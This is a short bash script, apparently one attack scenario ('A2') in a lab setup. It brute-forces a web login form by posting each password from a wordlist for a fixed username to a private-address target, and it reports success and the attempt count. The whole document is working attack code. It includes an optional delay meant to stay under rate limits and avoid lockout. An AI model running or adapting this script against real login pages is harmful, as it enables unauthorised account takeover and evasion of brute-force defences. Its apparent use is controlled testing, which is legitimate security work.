#!/usr/bin/env bash
# A2 against the app login form. Args: [target] [delay_seconds].
# Tries each password in /tmp/wl.txt until one is accepted (the server replies 302,
# a redirect to the data page). With a delay it stays under a few tries per minute.
# Prints: "<success yes|no> <attempts>".
set -eu
target="${1:-10.10.20.10}"; delay="${2:-0}"; user=amina; n=0
while IFS= read -r pw; do
  n=$((n+1))
  code=$(curl -s -o /dev/null -w '%{http_code}' -m 10 \
         --data-urlencode "username=$user" --data-urlencode "password=$pw" "http://$target/login")
  [ "$code" = 302 ] && { echo "yes $n"; exit 0; }
  sleep "$delay"
done < /tmp/wl.txt
echo "no $n"
